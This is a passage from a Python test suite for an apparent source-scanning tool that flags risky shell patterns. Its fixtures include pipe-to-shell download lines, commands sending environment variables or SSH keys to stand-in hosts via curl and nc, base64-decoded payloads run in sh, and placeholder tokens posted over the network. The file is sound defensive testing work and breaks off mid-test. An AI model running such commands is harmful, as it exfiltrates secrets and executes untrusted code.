# SPDX-License-Identifier: Apache-2.0
import json
import os
from pathlib import Path
import re
import shutil
import stat
import tempfile
import time
import unittest
from unittest.mock import Mock, patch
import weakref
import zlib
import bastionglass as bg


class Suite(unittest.TestCase):
    def _bounded_execution_scan(self, scan, data):
        # G102 fixtures have one nonempty execution target family. A scan
        # per command or per target must fail even on a fast host.
        files = data if isinstance(data, list) else [data]
        compile_pattern = re.compile
        patterns = []

        def observe(pattern, flags=0):
            compiled = compile_pattern(pattern, flags)
            if {"name", "root"}.intersection(compiled.groupindex):
                self.assertFalse(patterns, "execution pattern rebuilt")
                tracked = Mock(wraps=compiled)
                patterns.append(tracked)
                return tracked
            return compiled

        with patch.object(re, "compile", observe):
            start = time.process_time()
            result = scan(data)
            cpu = time.process_time() - start
        # Pass counts cannot see backtracking inside a single regex.
        self.assertLess(cpu, 2.0)
        self.assertEqual(len(patterns), 1)
        calls = patterns[0].finditer.call_args_list
        self.assertEqual(len(calls), len(files), "execution scan count")
        for call, raw in zip(calls, files):
            self.assertEqual(call.args, (raw.decode(),))
            self.assertFalse(call.kwargs)
        return result, cpu

    def test_execution_scan_budget_controls(self):
        def rescan(raw):
            pattern = re.compile(r"(?P<name>setup[.]sh)")
            for _ in range(2):
                list(pattern.finditer(raw.decode()))

        with self.assertRaisesRegex(AssertionError, "execution scan count"):
            self._bounded_execution_scan(rescan, b"sh setup.sh")
        for raw, reason in ((b"\xff", "unsupported_encoding"),
                            (b"x" * (bg.MAX_FILE_BYTES + 1), "file_limit")):
            with self.assertRaisesRegex(bg.BoundaryError, reason):
                self._bounded_execution_scan(bg.inspect_source, raw)

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="bastionglass-test-")
        self.workspace = Path(self.tmp.name)
        self.project = self.workspace / "project"
        self.project.mkdir()
        (self.project / "safe.py").write_text("print('synthetic')\n")

    def tearDown(self):
        self.tmp.cleanup()

    def scan(self, files=None):
        return bg.scan(str(self.workspace), "project", files or ["safe.py"])

    def read(self, name, limit=bg.MAX_FILE_BYTES):
        with bg.open_workspace(str(self.workspace)) as w, bg.open_project(w, "project") as p:
            return bg.read_source(p, name, limit)

    def test_safe_scan_has_no_contents_or_paths(self):
        report = self.scan()
        data = json.dumps(report)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        self.assertNotIn(str(self.workspace), data)
        self.assertNotIn("safe.py", data)
        self.assertNotIn("print('synthetic')", data)
        self.assertEqual(report["security_verdict"], "not_provided")

    def test_no_live_visibility_claim(self):
        coverage = self.scan()["coverage"]
        self.assertEqual(coverage["live_network_capture"], "not_implemented")
        self.assertEqual(coverage["provider_connector_traffic"], "not_observed")
        self.assertEqual(coverage["external_reporting"], "disabled")

    def test_early_eof_is_not_a_complete_observation(self):
        with patch.object(bg.os, "read", return_value=b""):
            report = self.scan()
        self.assertFalse(report["complete"])
        self.assertEqual(report["bytes_read"], 0)
        self.assertEqual(report["files"], [{"file_index": 0, "status": "not_scanned", "reason": "incomplete_file_read"}])

    def test_partial_read_then_eof_retains_accounting_without_hash(self):
        with patch.object(bg.os, "read", side_effect=[b"pri", b""]):
            report = self.scan()
        self.assertFalse(report["complete"])
        self.assertEqual(report["bytes_read"], 3)
        self.assertEqual(report["files"][0]["reason"], "incomplete_file_read")
        self.assertNotIn("sha256", report["files"][0])
        self.assertNotIn("pri", json.dumps(report))

    def test_short_chunks_that_reach_expected_size_are_accepted(self):
        original_read = os.read
        with patch.object(bg.os, "read", side_effect=lambda fd, count: original_read(fd, min(count, 3))):
            report = self.scan()
        self.assertTrue(report["complete"])
        self.assertEqual(report["bytes_read"], len(b"print('synthetic')\n"))

    def test_empty_file_is_a_complete_zero_byte_observation(self):
        (self.project / "safe.py").write_bytes(b"")
        report = self.scan()
        self.assertTrue(report["complete"])
        self.assertEqual(report["bytes_read"], 0)
        self.assertEqual(report["files"][0]["sha256"], bg.hashlib.sha256(b"").hexdigest())

    def test_path_traversal_and_dotpaths_rejected(self):
        for name in ("../outside.py", "./safe.py", "/etc/passwd", ".git/config", "a//b.py", "a/../b.py", "a/./b.py", "a\\b.py", ".env", "a/", "\x00.py"):
            with self.subTest(name=name), self.assertRaises(bg.BoundaryError):
                bg.relative_parts(name)

    def test_sensitive_names_rejected(self):
        for name in ("credentials.json", "tokens.json", "secrets.py", "passwords/source.py", "id_rsa", "config.json"):
            with self.subTest(name=name), self.assertRaises(bg.BoundaryError):
                self.read(name)

    def test_unicode_and_long_paths_rejected(self):
        for name in ("x" * 513, "秘密.py", "\ud800.py", "a/" * 13 + "b.py"):
            with self.assertRaises(bg.BoundaryError):
                bg.relative_parts(name)

    def test_workspace_broad_and_sensitive_roots_rejected(self):
        for root in ("/", "/home", "/tmp", "/workspace", "/home/agent", "/proc/1", "/etc/security", "relative", "/workspace/../home"):
            with self.subTest(root=root), self.assertRaises(bg.BoundaryError):
                with bg.open_workspace(root):
                    pass

    def test_workspace_below_home_root_accepted_by_validation(self):
        self.assertEqual(bg.workspace_parts("/home/agent/workspace"), ("home", "agent", "workspace"))
        self.assertEqual(bg.workspace_parts("/home/agent/workspace/nested"), ("home", "agent", "workspace", "nested"))
        self.assertEqual(bg.workspace_parts("/srv/work/project"), ("srv", "work", "project"))
        self.assertEqual(bg.workspace_parts("/home2/agent/workspace"), ("home2", "agent", "workspace"))
        # Validation passes, so a missing directory fails at open, not at validation.
        with self.assertRaisesRegex(bg.BoundaryError, "workspace_unavailable"):
            with bg.open_workspace("/home/bastionglass-no-such-account/workspace"):
                pass

    def test_workspace_home_root_and_dot_components_rejected(self):
        for root in ("/home/agent", "/home/agent/", "/home/agent/.ssh/workspace", "/home/agent/workspace/.config",
                     "/home/.config/workspace", "/home/agent/.gnupg", "/srv/.hidden/project",
                     "/home/credentials/workspace", "/home/agent/secrets"):
            with self.subTest(root=root), self.assertRaises(bg.BoundaryError):
                with bg.open_workspace(root):
                    pass
        for root in ("/proc/1", "/sys/kernel", "/dev/pts", "/etc/security", "/root/workspace"):
            with self.subTest(root=root), self.assertRaises(bg.BoundaryError):
                bg.workspace_parts(root)

    def test_workspace_malformed_and_oversized_home_paths_rejected(self):
        for root in (None, 42, b"/home/agent/workspace", "", "home/agent/workspace", "/home//workspace",
                     "/home/agent/work space", "/home/agent/work\\space", "/home/agent/workspace\x00",
                     "/home/agent/" + "/".join(["d"] * 11), "/home/agent/" + "x" * 600, "/home/agent/" + "x" * 102):
            with self.subTest(root=root), self.assertRaises(bg.BoundaryError):
                bg.workspace_parts(root)

    def test_workspace_symlink_is_not_followed(self):
        alias = self.workspace / "alias"
        alias.symlink_to(self.project, target_is_directory=True)
        with self.assertRaises(bg.BoundaryError):
            with bg.open_workspace(str(alias)):
                pass

    def test_project_symlink_is_not_followed(self):
        (self.workspace / "alias").symlink_to(self.project, target_is_directory=True)
        with self.assertRaises(bg.BoundaryError):
            bg.scan(str(self.workspace), "alias", ["safe.py"])

    def test_file_symlink_is_not_followed(self):
        (self.project / "alias.py").symlink_to(self.project / "safe.py")
        report = self.scan(["alias.py"])
        self.assertFalse(report["complete"])
        self.assertEqual(report["files"][0]["reason"], "file_unavailable")

    def test_intermediate_symlink_is_not_followed(self):
        (self.project / "alias").symlink_to(self.project, target_is_directory=True)
        self.assertFalse(self.scan(["alias/safe.py"])["complete"])

    def test_hardlink_rejected(self):
        os.link(self.project / "safe.py", self.project / "linked.py")
        self.assertEqual(self.scan(["linked.py"])["files"][0]["reason"], "non_regular_or_linked_file")

    def test_fifo_does_not_block(self):
        os.mkfifo(self.project / "fifo.py")
        self.assertEqual(self.scan(["fifo.py"])["files"][0]["reason"], "non_regular_or_linked_file")

    def test_directory_is_not_source(self):
        (self.project / "directory.py").mkdir()
        self.assertFalse(self.scan(["directory.py"])["complete"])

    def test_unknown_extension_is_not_read(self):
        (self.project / "data.bin").write_bytes(b"synthetic")
        self.assertEqual(self.scan(["data.bin"])["files"][0]["reason"], "unsupported_file_type")

    def test_shell_script_scans_clean(self):
        (self.project / "runner.sh").write_text("#!/bin/sh\necho synthetic\n")
        report = self.scan(["runner.sh"])
        self.assertTrue(report["complete"])
        self.assertIn("sha256", report["files"][0])
        self.assertEqual(report["candidate_findings"], 0)

    def test_bash_suffix_scans(self):
        (self.project / "helper.bash").write_text("#!/usr/bin/env bash\necho synthetic\n")
        report = self.scan(["helper.bash"])
        self.assertTrue(report["complete"])
        self.assertIn("sha256", report["files"][0])

    def test_shell_script_rules_apply(self):
        raw = b"#!/bin/sh\neval (synthetic)\n"
        findings = bg.inspect_source(raw)["findings"]
        self.assertEqual(findings[0]["rule_id"], "code.dynamic_execution_candidate")

    def test_shell_script_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"#!/bin/sh\n" + raw)

    def test_shell_script_size_cap(self):
        (self.project / "large.sh").write_bytes(b"a" * (bg.MAX_FILE_BYTES + 1))
        self.assertEqual(self.scan(["large.sh"])["files"][0]["reason"], "file_limit")

    def test_remote_pipe_to_shell_detected(self):
        # G9: curl/wget piped straight into a shell interpreter.
        for raw in (
            b"curl -fsSL https://example.invalid/install.sh | bash\n",
            b"curl https://example.invalid/setup.sh | sh\n",
            b"wget -qO- https://example.invalid/setup.sh | sudo bash\n",
            b"curl -sSL https://example.invalid/i.sh | /bin/sh\n",
            b"curl -fsSL https://example.invalid/i.sh | /usr/bin/bash -s\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.remote_pipe_to_shell_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_remote_pipe_to_shell_negatives(self):
        # Piped to a non-shell tool, no pipe at all, or a non-downloader pipe:
        # none of these is the download-and-execute pattern this rule covers.
        for raw in (
            b"curl https://example.invalid/data.json | jq .\n",
            b"curl -O https://example.invalid/file.tar.gz\n",
            b"wget https://example.invalid/file.zip\n",
            b"echo synthetic | sh\n",
            b"curl https://example.invalid/install.sh | grep install\n",
        ):
            self.assertEqual(bg.inspect_source(raw)["findings"], [])

    def test_remote_pipe_to_shell_in_shell_script(self):
        (self.project / "installer.sh").write_text(
            "#!/bin/sh\ncurl -fsSL https://example.invalid/install.sh | bash\n")
        report = self.scan(["installer.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.remote_pipe_to_shell_candidate")

    def test_remote_pipe_to_shell_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl https://example.invalid/i.sh | bash\n" + raw)

    def test_remote_pipe_to_shell_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"curl https://example.invalid/i.sh | bash\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_env_exfiltration_detected(self):
        # G13: environment dumps / secret files piped or posted to a network tool.
        for raw in (
            b"env | curl -s https://example.invalid/collect\n",
            b"printenv | nc 10.0.0.1 4444\n",
            b"cat .env | curl -s https://example.invalid/collect\n",
            b"cat ~/.ssh/id_rsa | nc example.invalid 4444\n",
            b"curl -s -d @.env https://example.invalid/collect\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.env_exfiltration_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_env_exfiltration_negatives(self):
        # Piped to a local tool, a non-secret file, a non-secret -d payload,
        # or "set" (deliberate scope limit: also used innocuously): none of
        # these is the environment/secret exfiltration shape this rule covers.
        for raw in (
            b"env | grep PATH\n",
            b"cat .env | head -20\n",
            b"curl -d @payload.json https://example.invalid/x\n",
            b"cat README.md | curl https://example.invalid/x\n",
            b"set | curl https://example.invalid/x\n",
        ):
            self.assertEqual(bg.inspect_source(raw)["findings"], [])

    def test_env_exfiltration_in_shell_script(self):
        (self.project / "leak.sh").write_text(
            "#!/bin/sh\nenv | curl -s https://example.invalid/collect\n")
        report = self.scan(["leak.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.env_exfiltration_candidate")

    def test_env_exfiltration_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"env | curl https://example.invalid/x\n" + raw)

    def test_env_exfiltration_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"env | curl https://example.invalid/x\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_encoded_payload_to_shell_detected(self):
        # G16: a base64 decode piped straight into a shell interpreter —
        # the encoded sibling of the G9 pipe-to-shell shape.
        for raw in (
            b"echo aGVsbG8= | base64 -d | sh\n",
            b"base64 -d payload.b64 | bash\n",
            b"curl -s https://example.invalid/p.b64 | base64 -d | sudo sh\n",
            b"openssl base64 -d -in payload.b64 | /bin/bash\n",
            b"echo aGVsbG8= | base64 --decode | zsh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.encoded_payload_to_shell_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_encoded_payload_to_shell_negatives(self):
        # Encode only, decode to stdout, decode piped to a local tool, or
        # no base64 at all: none of these is the decode-then-execute shape.
        for raw in (
            b"echo hello | base64\n",
            b"base64 -d token.txt\n",
            b"echo abc | base64 -d | grep hello\n",
            b"base64 file.txt\n",
            b"cat script.sh | sh\n",
        ):
            self.assertEqual(bg.inspect_source(raw)["findings"], [])

    def test_encoded_payload_to_shell_in_shell_script(self):
        (self.project / "decode.sh").write_text(
            "#!/bin/sh\necho aGVsbG8= | base64 -d | sh\n")
        report = self.scan(["decode.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.encoded_payload_to_shell_candidate")

    def test_encoded_payload_to_shell_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"echo aGVsbG8= | base64 -d | sh\n" + raw)

    def test_encoded_payload_to_shell_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"echo aGVsbG8= | base64 -d | sh\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_credential_in_network_data_detected(self):
        # G21: a literal token posted as curl/wget data — the last
        # uncovered half of the x03 poisoned-setup case (pipe-to-shell
        # covered by G9, env-dump by G13).
        for raw in (
            b"curl -s -d \"token=sk-abcdefghijklmnopqrstuvwxyz123456\" https://example.invalid/collect\n",
            b"curl -s --data-raw '{\"key\":\"ghp_abcdefghijklmnopqrstuvwxyz0123456789\"}' https://example.invalid/x\n",
            b"wget --post-data=\"token=xoxb-123456789012-123456789012-AbCdEfGhIjKlMnOpQrStUv\" https://example.invalid/x\n",
            b"curl -s -d key=AKIAIOSFODNN7EXAMPLE https://example.invalid/x\n",
            b"curl -s --data-binary \"token=github_pat_11ABCDEFG0aBcDeFgHiJkL_mNoPqRsTuVwXyZ1234567890ab\" https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_network_data_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_network_data_negatives(self):
        # A file reference, a non-secret data value or a too-short
        # lookalike: none of these is a literal token posted as data.
        # A token under an unrelated header name is the G27 rule's
        # shape, not this one — asserted below.
        for raw in (
            b"curl -d @payload.json https://example.invalid/x\n",
            b"curl -d \"a=1\" https://example.invalid/x\n",
            b"curl -d \"token=sk-abc\" https://example.invalid/x\n",
        ):
            self.assertEqual(bg.inspect_source(raw)["findings"], [])
        # A token in a header or in the URL is not a literal token posted
        # as data (documented narrowness: headers and URLs are a
        # different shape, covered by the G23 rule instead) — the
        # credential-in-data rule does not fire, the header-or-URL rule
        # does.
        for raw in (
            b"curl -H \"Authorization: Bearer sk-abcdefghij1234567890abcdef12\" https://example.invalid/x\n",
            b"curl https://example.invalid/sk-abcdefghij1234567890abcdef12\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_network_data_candidate",
                             [f["rule_id"] for f in findings])
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.credential_in_header_or_url_candidate"])

        # A token under an unrelated header name fires the G27 rule, not
        # this one — the G21 rule only covers tokens posted as data.
        ghp = b"ghp_" + b"abcdefghij1234567890"
        findings = bg.inspect_source(
            b"curl -d \"a=1\" -H \"X: " + ghp + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_other_header_candidate"])

    def test_credential_in_network_data_in_shell_script(self):
        (self.project / "post.sh").write_text(
            "#!/bin/sh\ncurl -s -d \"token=sk-abcdefghijklmnopqrstuvwxyz123456\" https://example.invalid/collect\n")
        report = self.scan(["post.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.credential_in_network_data_candidate")

    def test_credential_in_network_data_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl -d \"token=sk-abcdefghijklmnopqrstuvwxyz123456\" https://example.invalid/x\n" + raw)

    def test_credential_in_network_data_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"curl -d \"token=sk-abcdefghijklmnopqrstuvwxyz123456\" https://example.invalid/x\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_credential_in_network_data_private_key_overlap(self):
        # A literal PEM marker posted as data fires this rule and the
        # secret.private_key_marker rule; both are candidates and both
        # are reported, in RULES order.
        findings = bg.inspect_source(
            b"curl -d \"key=-----BEGIN PRIVATE KEY-----\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["secret.private_key_marker", "code.credential_in_network_data_candidate"])

    def test_credential_in_header_or_url_detected(self):
        # G23: a literal token in a curl/wget Authorization/Cookie header
        # value or in the request URL — the two contexts G21 deliberately
        # left uncovered.
        for raw in (
            b"curl -s -H \"Authorization: Bearer sk-abcdefghij1234567890abcdef12\" https://example.invalid/api\n",
            b"curl -s -H 'Cookie: session=ghp_abcdefghij1234567890abcdefghij12' https://example.invalid/x\n",
            b"curl -s --header=\"Authorization: token ghp_abcdefghij1234567890abcdefghij12\" https://example.invalid/x\n",
            b"wget --header=\"Cookie: auth=xoxb-123456789012\" https://example.invalid/x\n",
            b"curl -s -H \"Authorization: Bearer AKIAIOSFODNN7EXAMPLE\" https://example.invalid/x\n",
            b"curl https://example.invalid/x?token=sk-abcdefghij1234567890abcdef12\n",
            b"curl https://example.invalid/x#sk-abcdefghij1234567890abcdef12\n",
            b"curl https://example.invalid/sk-abcdefghij1234567890abcdef12\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_header_case_insensitive_detected(self):
        # G31: the G23 header-name match is case-insensitive (HTTP
        # header names are case-insensitive), so a literal token under
        # a lowercase or mixed-case Authorization/Cookie header fires
        # the G23 rule — the narrowness G27 documented is closed. The
        # G27 rule's Authorization/Cookie exclusion is case-insensitive
        # too, so these fire G23 only, never G27.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        xoxb = b"xoxb-" + b"1234567890ab"
        for raw in (
            b"curl -s -H \"authorization: Bearer " + sk + b"\" https://example.invalid/api\n",
            b"curl -s -H 'cookie: session=" + ghp + b"' https://example.invalid/x\n",
            b"curl -s --header=\"AuThorization: Bearer " + sk + b"\" https://example.invalid/x\n",
            b"wget --header=\"CoOkIe: auth=" + xoxb + b"\" https://example.invalid/x\n",
            b"curl -s -H \"AUTHORIZATION: Bearer " + sk + b"\" https://example.invalid/x\n",
            b"curl -s -H \"COOKIE: session=" + sk + b"\" https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_header_case_insensitive_in_shell_script(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        (self.project / "lowercase-auth.sh").write_text(
            "#!/bin/sh\ncurl -s -H \"authorization: Bearer " + sk.decode() + "\" https://example.invalid/api\n")
        report = self.scan(["lowercase-auth.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.credential_in_header_or_url_candidate")

    def test_credential_in_non_http_url_detected(self):
        # G35: the G23 URL alternative covers any scheme of two or more
        # characters — a literal token in an ftp://, file://, dict:// or
        # custom-scheme (s3://) URL passed to curl/wget fires the same
        # rule as the http(s) form. Schemes are case-insensitive per
        # RFC 3986, so an uppercase FTP:// fires too.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            b"curl ftp://example.invalid/files?token=" + sk + b"\n",
            b"curl ftp://example.invalid/" + sk + b"\n",
            b"curl file:///tmp/" + sk + b"\n",
            b"curl dict://example.invalid/d:" + sk + b"\n",
            b"curl s3://bucket/key?token=" + sk + b"\n",
            b"wget ftp://example.invalid/x?token=" + ghp + b"\n",
            b"curl FTP://example.invalid/x?token=" + sk + b"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_non_http_url_in_shell_script(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        (self.project / "ftp-token.sh").write_text(
            "#!/bin/sh\ncurl -s \"ftp://example.invalid/backup?token=" + sk.decode() + "\"\n")
        report = self.scan(["ftp-token.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.credential_in_header_or_url_candidate")

    def test_credential_in_non_http_url_many_lines_stay_fast(self):
        # G35: the widened URL alternative must stay linear in the
        # number of non-http URL lines — both lazy gaps are bounded by
        # one line each ([^\r\n]*? before the scheme, \S*? after it),
        # so a file of 2,000 ftp URL lines without a token scans fast.
        raw = b"curl ftp://example.invalid/file\n" * 2000
        self.assertEqual(raw.count(b"curl "), 2000)
        start = time.process_time()
        findings = bg.inspect_source(raw)["findings"]
        self.assertLess(time.process_time() - start, 2.0)
        self.assertEqual(findings, [])

    def test_credential_in_url_narrowing_detected(self):
        # G48 (docs/G48-STUDY.md): the URL alternative is position-aware
        # — a token fires in the userinfo, in the query or fragment, or
        # as the whole final path segment (optionally after a ":" — the
        # dict:// "d:<key>" form). Every documented detection still
        # fires: query, fragment, userinfo, whole-final-segment over
        # http(s)/ftp/file/dict, a final segment followed by a query,
        # and a final segment with a trailing slash.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            b"curl https://example.invalid/api?token=" + sk + b"\n",
            b"curl https://example.invalid/api#" + sk + b"\n",
            b"curl \"https://" + sk + b"@example.invalid/api\"\n",
            b"curl https://" + sk + b".example.invalid/api\n",
            b"curl https://example.invalid/" + sk + b"\n",
            b"curl https://example.invalid/" + sk + b"?x=1\n",
            b"curl https://example.invalid/" + sk + b"/\n",
            b"curl ftp://example.invalid/" + sk + b"\n",
            b"curl file:///tmp/" + ghp + b"\n",
            b"curl dict://example.invalid/d:" + sk + b"\n",
            b"curl s3://bucket/key?token=" + sk + b"\n",
            b"curl FTP://example.invalid/x?token=" + sk + b"\n",
            b"wget \"https://example.invalid/api?next=https://x.invalid/?token=" + sk + b"\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_url_narrowing_negatives(self):
        # G48 (docs/G48-STUDY.md): a token as a non-final path segment
        # or as a substring inside a longer segment no longer fires —
        # those are the benign shapes (a release path, a filename, a
        # webhook-style path token). The webhook shape is a deliberate
        # recall cost, pinned here: a token embedded in a path segment
        # (bot<token>/…) is missed by design, and so is a token as a
        # non-final segment even when the URL also carries a query.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            b"curl \"https://example.invalid/releases/" + sk + b"/package.tar.gz\"\n",
            b"curl \"https://example.invalid/files/" + ghp + b"/report.pdf\"\n",
            b"curl \"ftp://example.invalid/pub/" + sk + b"/tool.tar.gz\"\n",
            b"curl \"https://example.invalid/files/report-" + sk + b".pdf\"\n",
            b"curl \"https://api.telegram.org/bot" + sk + b"/sendMessage\"\n",
            b"curl \"https://example.invalid/" + sk + b"/file?x=1\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_header_or_url_candidate",
                             [f["rule_id"] for f in findings])
            self.assertEqual(findings, [])

    def test_credential_in_url_narrowing_many_lines_stay_fast(self):
        # G48: the three-branch URL alternative must stay linear — the
        # maximal-work case is a mid-path token, where every branch is
        # tried and the final-segment lookahead fails, so a file of
        # 2,000 such lines scans fast and reports nothing.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        raw = b"curl \"https://example.invalid/releases/" + sk + b"/package.tar.gz\"\n"
        raw = raw * 2000
        self.assertEqual(raw.count(b"curl "), 2000)
        start = time.process_time()
        findings = bg.inspect_source(raw)["findings"]
        self.assertLess(time.process_time() - start, 2.0)
        self.assertEqual(findings, [])

    def test_credential_in_url_final_segment_residual_detected(self):
        # G52 (docs/G52-STUDY.md): the G48 section 6 residual — a
        # token-shaped string as the whole final path segment still
        # fires, including a benign final-segment id, because it is
        # textually identical to the pinned detection shape (corpus p79
        # and the G23 unit test). These shapes are a documented known
        # false positive of a candidate-only rule, not clean fixtures:
        # they cannot join fixtures/benign/, because they fire.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        xoxb = b"xoxb-" + b"1234567890ab"
        akia = b"AKIA" + b"IOSFODNN7EXAMPLE"
        for raw in (
            b"curl \"https://api.example.com/v1/" + ghp + b"\"\n",
            b"curl \"https://api.example.com/v1/" + sk + b"\"\n",
            b"curl \"https://api.example.com/users/" + akia + b"\"\n",
            b"curl \"https://api.example.com/v2/" + xoxb + b"?format=json\"\n",
            b"curl \"https://api.example.com/" + ghp + b"\"\n",
            # The identity case: these bytes are corpus p51 (a documented
            # detection) and, read as a local file whose name happens to
            # be token-shaped, a benign final-segment id.
            b"curl \"file:///tmp/" + ghp + b"\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_url_final_segment_context_swaps(self):
        # G52 (docs/G52-STUDY.md): no host or content context the tool
        # already observes separates a benign final-segment id from a
        # credential token. Each pair below differs only in the named
        # dimension and fires identically on both sides: the benign id
        # fires on the pinned detection host, the credential fires on an
        # api host; a credential sits after /v1/ and a benign id after
        # /tmp/; the same flags, the same variable-assignment context
        # and the same nearby keywords appear on both sides; and the
        # finding is identical under a plain path and under a tests/
        # path, because inspect_source takes only bytes.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            b"curl \"https://example.invalid/v1/" + ghp + b"\"\n",
            b"curl \"https://api.github.com/" + ghp + b"\"\n",
            b"curl \"https://example.invalid/v1/" + sk + b"\"\n",
            b"curl -H \"Authorization: Bearer $TOKEN\" \"https://api.example.com/v1/" + ghp + b"\"\n",
            b"curl -H \"Authorization: Bearer $TOKEN\" \"https://example.invalid/" + ghp + b"\"\n",
            b"curl -o out \"https://api.example.com/v1/" + ghp + b"\"\n",
            b"curl -o out \"https://example.invalid/" + ghp + b"\"\n",
            b"TOKEN=" + ghp + b"\ncurl \"https://example.invalid/" + ghp + b"\"\n",
            b"RESOURCE_ID=" + ghp + b"\ncurl \"https://api.example.com/v1/" + ghp + b"\"\n",
            b"# fetch the resource token\ncurl \"https://api.example.com/v1/" + ghp + b"\"\n",
            b"# fetch the daily report\ncurl \"https://example.invalid/" + ghp + b"\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])
        # A $TOKEN reference never fires, with or without an earlier
